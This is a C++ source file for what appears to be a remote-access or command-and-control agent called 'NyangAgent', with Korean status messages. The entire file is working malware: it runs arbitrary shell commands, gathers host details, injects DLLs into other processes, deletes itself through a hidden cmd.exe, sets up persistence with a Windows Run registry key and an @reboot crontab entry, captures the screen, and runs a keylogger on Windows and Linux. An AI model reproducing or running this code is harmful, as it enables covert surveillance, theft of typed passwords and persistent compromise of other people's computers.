#include "commands.hpp"
#include <cstdio>
#include <array>
#include <cstdlib>
#include <cstring>
#include <fstream>
#include <sstream>
#ifndef _WIN32
#include <sys/stat.h>
#include <unistd.h>
#include <pwd.h>
#include <ifaddrs.h>
#include <netdb.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <sys/utsname.h>
#include <dirent.h>
#include <fcntl.h>
#include <sys/select.h>
#include <linux/input.h>
#include <X11/Xlib.h>
#include <X11/keysym.h>
#include <X11/XKBlib.h>
#endif
#include <filesystem>
#include <thread>
#include <atomic>
#include <mutex>
#include <vector>
#include <string>
#include <algorithm>

#ifdef _WIN32
#include <windows.h>
#include <tlhelp32.h>
#endif

#ifdef _WIN32
DWORD GetTargetProcessId(const wchar_t* processName) {
    DWORD processId = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe32;
        pe32.dwSize = sizeof(PROCESSENTRY32W);
        if (Process32FirstW(hSnap, &pe32)) {
            do {
                if (_wcsicmp(pe32.szExeFile, processName) == 0) {
                    processId = pe32.th32ProcessID;
                    break;
                }
            } while (Process32NextW(hSnap, &pe32));
        }
        CloseHandle(hSnap);
    }
    return processId;
}

bool InjectDLL(DWORD processId, const char* dllPath) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) return false;
    size_t pathLen = strlen(dllPath) + 1;
    LPVOID pRemoteMem = VirtualAllocEx(hProcess, NULL, pathLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    WriteProcessMemory(hProcess, pRemoteMem, (LPVOID)dllPath, pathLen, NULL);
    LPVOID pLoadLibrary = (LPVOID)GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pLoadLibrary, pRemoteMem, 0, NULL);

    if (hThread) {
        CloseHandle(hThread);
        CloseHandle(hProcess);
        return true;
    }
    CloseHandle(hProcess);
    return false;
}

void SelfDeleteAndExit() {
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);
    std::string cmd = "cmd.exe /c timeout /t 1 /nobreak > NUL & del /f /q \"" + std::string(path) + "\"";
    
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    CreateProcessA(NULL, (LPSTR)cmd.c_str(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    
    ExitProcess(0);
}
#endif

namespace {
std::string trim(const std::string& value) {
    size_t start = value.find_first_not_of(" \t\r\n");
    if (start == std::string::npos) return "";
    size_t end = value.find_last_not_of(" \t\r\n");
    return value.substr(start, end - start + 1);
}
std::string shell_escape(const std::string& value) {
    std::string escaped;
    escaped.reserve(value.size() + 2);
    escaped.push_back('\'');
    for (char ch : value) {
        if (ch == '\'') {
            escaped += "'\\''";
        } else {
            escaped.push_back(ch);
        }
    }
    escaped.push_back('\'');
    return escaped;
}
std::string get_current_user() {
#ifdef _WIN32
    char buffer[256] = {};
    DWORD size = static_cast<DWORD>(sizeof(buffer));
    if (GetUserNameA(buffer, &size)) return trim(buffer);
    return "unknown";
#else
    struct passwd* pwd = getpwuid(getuid());
    if (pwd && pwd->pw_name) return trim(pwd->pw_name);
    return "unknown";
#endif
}
std::string get_host_name() {
#ifdef _WIN32
    char buffer[256] = {};
    DWORD size = static_cast<DWORD>(sizeof(buffer));
    if (GetComputerNameA(buffer, &size)) return trim(buffer);
#else
    char buffer[256] = {};
    if (gethostname(buffer, sizeof(buffer)) == 0) return trim(buffer);
#endif
    return "unknown";
}
std::string get_os_name() {
#ifdef _WIN32
    return "Windows OS";
#else
    struct utsname uts{};
    if (uname(&uts) == 0) {
        std::string value = uts.sysname;
        if (!value.empty()) {
            value += " ";
            value += uts.release;
        }
        return trim(value);
    }
    return "Linux OS";
#endif
}
std::string get_primary_ip() {
#ifdef _WIN32
    return "127.0.0.1";
#else
    struct ifaddrs* addresses = nullptr;
    if (getifaddrs(&addresses) == 0) {
        std::string ip;
        for (struct ifaddrs* cursor = addresses; cursor != nullptr; cursor = cursor->ifa_next) {
            if (!cursor->ifa_addr || cursor->ifa_addr->sa_family != AF_INET) continue;
            if (std::string(cursor->ifa_name) == "lo") continue;
            struct sockaddr_in* addr = reinterpret_cast<struct sockaddr_in*>(cursor->ifa_addr);
            char buffer[INET_ADDRSTRLEN] = {};
            if (inet_ntop(AF_INET, &addr->sin_addr, buffer, sizeof(buffer))) {
                ip = trim(buffer);
                break;
            }
        }
        freeifaddrs(addresses);
        if (!ip.empty()) return ip;
    }
    return "127.0.0.1";
#endif
}
std::string resolve_current_executable_path() {
#ifdef _WIN32
    char buffer[MAX_PATH] = {};
    DWORD size = GetModuleFileNameA(nullptr, buffer, MAX_PATH);
    if (size == 0 || size == MAX_PATH) return "";
    return trim(buffer);
#else
    std::error_code ec;
    std::filesystem::path path = std::filesystem::read_symlink("/proc/self/exe", ec);
    if (ec) path = std::filesystem::current_path() / "c2_agent";
    return path.string();
#endif
}

#ifndef _WIN32
bool is_wayland_environment() {
    return std::getenv("WAYLAND_DISPLAY") != nullptr;
}

std::vector<char> query_x11_keymap(Display* display) {
    std::vector<char> keys(32);
    XQueryKeymap(display, keys.data());
    return keys;
}

char x11_keysym_to_char(KeySym sym) {
    if (sym >= XK_a && sym <= XK_z) return static_cast<char>('a' + (sym - XK_a));
    if (sym >= XK_A && sym <= XK_Z) return static_cast<char>('A' + (sym - XK_A));
    if (sym >= XK_0 && sym <= XK_9) return static_cast<char>('0' + (sym - XK_0));
    switch (sym) {
        case XK_space: return ' ';
        case XK_Return: return '\n';
        case XK_Tab: return '\t';
        case XK_BackSpace: return '\b';
        case XK_period: return '.';
        case XK_comma: return ',';
        case XK_minus: return '-';
        case XK_equal: return '=';
        case XK_slash: return '/';
        case XK_semicolon: return ';';
        case XK_apostrophe: return '\'';
        case XK_bracketleft: return '[';
        case XK_bracketright: return ']';
        case XK_backslash: return '\\';
        case XK_grave: return '`';
        default: return 0;
    }
}

char x11_keycode_to_char(Display* display, unsigned int keycode) {
    KeySym sym = XkbKeycodeToKeysym(display, static_cast<KeyCode>(keycode), 0, 0);
    return x11_keysym_to_char(sym);
}

std::vector<int> open_input_event_devices() {
    std::vector<int> fds;
    DIR* dir = opendir("/dev/input");
    if (!dir) return fds;

    struct dirent* entry;
    while ((entry = readdir(dir)) != nullptr) {
        if (strncmp(entry->d_name, "event", 5) != 0) continue;
        std::string path = std::string("/dev/input/") + entry->d_name;
        int fd = open(path.c_str(), O_RDONLY | O_NONBLOCK);
        if (fd >= 0) {
            fds.push_back(fd);
        }
    }
    closedir(dir);
    return fds;
}

char translate_keycode(uint16_t code) {
    if (code >= KEY_A && code <= KEY_Z) {
        return static_cast<char>('a' + (code - KEY_A));
    }
    if (code >= KEY_1 && code <= KEY_9) {
        return static_cast<char>('1' + (code - KEY_1));
    }
    if (code == KEY_0) return '0';
    switch (code) {
        case KEY_SPACE: return ' ';
        case KEY_ENTER:
        case KEY_KPENTER: return '\n';
        case KEY_TAB: return '\t';
        case KEY_BACKSPACE: return '\b';
        case KEY_DOT: return '.';
        case KEY_COMMA: return ',';
        case KEY_MINUS: return '-';
        case KEY_EQUAL: return '=';
        case KEY_SLASH: return '/';
        case KEY_SEMICOLON: return ';';
        case KEY_APOSTROPHE: return '\'';
        case KEY_LEFTBRACE: return '[';
        case KEY_RIGHTBRACE: return ']';
        case KEY_BACKSLASH: return '\\';
        case KEY_GRAVE: return '`';
        default: return 0;
    }
}
#endif
}

std::string AgentCommands::execute_shell(const std::string& cmd) {
    std::string result = "";
    std::array<char, 128> buffer;

#ifdef _WIN32
    auto pipe = _popen(cmd.c_str(), "r");
#else
    auto pipe = popen(cmd.c_str(), "r");
#endif

    if (!pipe) return "[!] 명령어 실행 실패";

    while (fgets(buffer.data(), buffer.size(), pipe) != nullptr) {
        result += buffer.data();
    }

#ifdef _WIN32
    _pclose(pipe);
#else
    pclose(pipe);
#endif

    return result.empty() ? "[*] 출력이 없습니다." : result;
}

std::string AgentCommands::collect_system_info() {
    std::ostringstream oss;
    oss << "user=" << trim(get_current_user()) << "\n";
    oss << "hostname=" << trim(get_host_name()) << "\n";
    oss << "os=" << trim(get_os_name()) << "\n";
    oss << "ip=" << trim(get_primary_ip()) << "\n";
    return oss.str();
}

std::string AgentCommands::inject_dll(const std::string& process_name, const std::string& dll_path) {
#ifdef _WIN32
    if (process_name.empty() || dll_path.empty()) {
        return "[!] 사용법 : injectdll <process_name> <dll_path>";
    }

    std::wstring wname(process_name.begin(), process_name.end());
    DWORD target_pid = GetTargetProcessId(wname.c_str());
    if (target_pid == 0) {
        return "[!] 대상 프로세스를 찾을 수 없습니다 : " + process_name;
    }

    if (!InjectDLL(target_pid, dll_path.c_str())) {
        return "[!] DLL 인젝션에 실패했습니다 : " + dll_path;
    }

    return "[*] DLL 인젝션에 성공했습니다 : " + dll_path + " -> " + process_name;
#else
    (void)process_name;
    (void)dll_path;
    return "[!] 이 플랫폼에서는 DLL 인젝션을 지원하지 않습니다.";
#endif
}

std::string AgentCommands::self_delete() {
#ifdef _WIN32
    SelfDeleteAndExit();
    return "[*] 자기 삭제 명령을 실행했습니다.";
#else
    return "[!] 이 플랫폼에서는 자기 삭제를 지원하지 않습니다.";
#endif
}

std::string AgentCommands::install_persistence() {
#ifdef _WIN32
    std::string agent_path = resolve_current_executable_path();
    if (agent_path.empty()) return "[!] 실행 경로 확인 불가";

    std::string reg_cmd = "reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v NyangAgent /d \"" + agent_path + "\" /f";
    return (std::system(reg_cmd.c_str()) == 0) ? "[*] 지속성 등록 완료 (Registry)" : "[!] 지속성 등록 실패";
#else
    std::string agent_path = resolve_current_executable_path();
    if (agent_path.empty()) return "[!] 실행 경로 확인 불가";

    const char* home = std::getenv("HOME");
    std::string home_dir = home ? home : "/tmp";
    std::string script_path = home_dir + "/.nyang_agent.sh";

    std::ofstream script(script_path, std::ios::trunc);
    if (!script) return "[!] 스크립트 생성 실패";
    script << "#!/bin/sh\nexec " << shell_escape(agent_path) << " >/tmp/nyang_agent.log 2>&1\n";
    script.close();

    chmod(script_path.c_str(), 0755);
    std::string cron_cmd = "(crontab -l 2>/dev/null | grep -v nyang_agent || true); printf '@reboot /bin/sh " + shell_escape(script_path) + "\\n' | crontab -";
    return (std::system(cron_cmd.c_str()) == 0) ? "[*] 지속성 등록 완료 (Crontab)" : "[!] 지속성 등록 실패";
#endif
}

std::string AgentCommands::capture_screen() {
#ifdef _WIN32
    std::string tmp_path = "C:\\Windows\\Temp\\shot.png";
    std::string cmd = "powershell -command \"Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.SendKeys]::SendWait('{PRTSC}'); Start-Sleep -m 500; $img = [System.Windows.Forms.Clipboard]::GetImage(); if ($img) { $img.Save('" + tmp_path + "', [System.Drawing.Imaging.ImageFormat]::Png) }\"";
    std::system(cmd.c_str());
#else
    std::string tmp_path = "/tmp/shot.png";
    std::string cmd = "grim " + shell_escape(tmp_path) + " 2>/dev/null || import -window root " + shell_escape(tmp_path) + " 2>/dev/null || xwd -root -silent | convert - " + shell_escape(tmp_path) + " 2>/dev/null";
    std::system(cmd.c_str());
#endif
    std::ifstream file(tmp_path, std::ios::binary);
    if (!file) {
        return "[!] 화면 캡처 실패 (도구 미설치 또는 권한 부족)";
    }

    std::string bytes((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
    file.close();
    std::filesystem::remove(tmp_path);

    if (bytes.empty()) return "[!] 캡처된 데이터가 없습니다.";
    return bytes;
}

namespace {
    std::atomic<bool> g_keylogger_running{false};
    std::thread g_keylogger_thread;
    std::string g_keylog_buffer;
    std::mutex g_keylog_mutex;

    void keylogger_worker() {
#ifdef _WIN32
        while (g_keylogger_running) {
            std::this_thread::sleep_for(std::chrono::milliseconds(10));
            for (int vkey = 8; vkey <= 255; ++vkey) {
                if (GetAsyncKeyState(vkey) & 0x8000) {
                    std::lock_guard<std::mutex> lock(g_keylog_mutex);
                    if (vkey >= 'A' && vkey <= 'Z') {
                        bool is_shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
                        char ch = is_shift ? vkey : (vkey + 32);
                        g_keylog_buffer.push_back(ch);
                    } else if (vkey >= '0' && vkey <= '9') {
                        g_keylog_buffer.push_back(vkey);
                    } else if (vkey == VK_SPACE) {
                        g_keylog_buffer.push_back(' ');
                    } else if (vkey == VK_RETURN) {
                        g_keylog_buffer += "\n[ENTER]\n";
                    } else if (vkey == VK_BACK) {
                        g_keylog_buffer += "[BACKSPACE]";
                    }
                    std::this_thread::sleep_for(std::chrono::milliseconds(150));
                }
            }
        }
#else
        if (!is_wayland_environment()) {
            Display* display = XOpenDisplay(nullptr);
            if (display) {
                std::vector<char> prev_map = query_x11_keymap(display);
                while (g_keylogger_running) {
                    std::this_thread::sleep_for(std::chrono::milliseconds(50));
                    std::vector<char> current_map = query_x11_keymap(display);
                    for (int byte_idx = 0; byte_idx < 32; ++byte_idx) {
                        unsigned char prev = prev_map[byte_idx];
                        unsigned char cur = current_map[byte_idx];
                        unsigned char diff = cur & ~prev;
                        if (diff == 0) continue;
                        for (int bit = 0; bit < 8; ++bit) {
                            if (diff & (1 << bit)) {
                                unsigned int keycode = byte_idx * 8 + bit;
                                char ch = x11_keycode_to_char(display, keycode);
                                std::lock_guard<std::mutex> lock(g_keylog_mutex);
                                if (ch != 0) g_keylog_buffer.push_back(ch);
                                else g_keylog_buffer += "[XKEY_" + std::to_string(keycode) + "]";
                            }
                        }
                    }
                    prev_map.swap(current_map);
                }
                XCloseDisplay(display);
            }
        } else {
            std::vector<int> fds = open_input_event_devices();
            if (fds.empty()) {
                return;
            }

            while (g_keylogger_running) {
                fd_set read_fds;
                FD_ZERO(&read_fds);
                int max_fd = -1;
                for (int fd : fds) {
                    FD_SET(fd, &read_fds);
                    max_fd = std::max(max_fd, fd);
                }
                timeval timeout{0, 200000};
                int ret = select(max_fd + 1, &read_fds, nullptr, nullptr, &timeout);
                if (ret <= 0) continue;

                for (int fd : fds) {
                    if (!FD_ISSET(fd, &read_fds)) continue;
                    input_event ev;
                    ssize_t n = read(fd, &ev, sizeof(ev));
                    if (n == sizeof(ev) && ev.type == EV_KEY && ev.value == 1) {
                        char ch = translate_keycode(ev.code);
                        if (ch != 0) {
                            std::lock_guard<std::mutex> lock(g_keylog_mutex);
                            g_keylog_buffer.push_back(ch);
                        } else {
                            std::lock_guard<std::mutex> lock(g_keylog_mutex);
                            g_keylog_buffer += "[KEY_" + std::to_string(ev.code) + "]";
                        }
                    }
                }
            }

            for (int fd : fds) {
                close(fd);
            }
        }
#endif
    }
}

void AgentCommands::start_keylogger() {
    if (g_keylogger_running) return;
    {
        std::lock_guard<std::mutex> lock(g_keylog_mutex);
        g_keylog_buffer.clear();
    }
    g_keylogger_running = true;
    g_keylogger_thread = std::thread(keylogger_worker);
}

void AgentCommands::stop_keylogger() {
    if (!g_keylogger_running) return;

    g_keylogger_running = false;
    if (g_keylogger_thread.joinable()) {
        g_keylogger_thread.join();
    }
}

std::string AgentCommands::get_keylog() {
    std::lock_guard<std::mutex> lock(g_keylog_mutex);
    return g_keylog_buffer.empty() ? "[*] 수집된 키로그 데이터가 없습니다." : g_keylog_buffer;
}